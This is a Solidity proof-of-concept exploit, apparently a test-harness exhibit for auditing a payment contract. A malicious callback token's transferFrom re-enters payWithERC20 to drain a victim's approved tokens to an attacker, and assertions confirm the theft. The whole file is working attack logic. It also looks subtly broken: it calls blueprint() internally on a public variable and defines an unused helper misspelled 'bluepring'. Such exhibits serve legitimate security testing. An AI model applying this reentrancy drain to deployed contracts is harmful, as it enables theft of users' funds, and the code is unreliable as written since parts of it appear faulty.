// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IPayment_277_L07_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract CallbackToken_277_L07_r1 {
    address public immutable blueprint;
    address public immutable mockToken;
    address public immutable victim;
    address public immutable attacker;
    bool private triggered;

    constructor(address _blueprint, address _mockToken, address _victim, address _attacker) {
        blueprint = _blueprint;
        mockToken = _mockToken;
        victim = _victim;
        attacker = _attacker;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (!triggered) {
            triggered = true;
            IPayment_277_L07_r1(blueprint()).payWithERC20(mockToken, 1000, victim, attacker);
        }
        return true;
    }

    function bluepring() internal view returns (address) {
        return blueprint;
    }
}

contract Exploit_277_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 drainAmount = 1000;
        uint256 initialBalance = 10_000;

        // Normal admin setup: enable mockToken and set normal create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), drainAmount);

        // Victim funds wallet and approves the protocol for the normal cost.
        mockToken.mint(victim, initialBalance);
        vm.prank(victim);
        mockToken.approve(address(blueprint), drainAmount);

        // Register watchers before the attack transfers funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker deploys a callback token whose transferFrom reenters payWithERC20.
        vm.prank(attacker);
        CallbackToken_277_L07_r1 callbackToken =
            new CallbackToken_277_L07_r1(address(blueprint), address(mockToken), victim, attacker);

        // Attacker triggers the callback token transfer; the callback drains victim's mockToken.
        vm.prank(attacker);
        blueprint.payWithERC20(
            address(callbackToken), 1, attacker, blueprint.feeCollectionWalletAddress()
        );

        // Harmful outcome: victim lost approved tokens, attacker gained them.
        assertEq(mockToken.balanceOf(victim), initialBalance - drainAmount, "victim did not lose funds");
        assertEq(mockToken.balanceOf(attacker), drainAmount, "attacker did not gain funds");

        _impact("token_decimals", 18);
    }
}
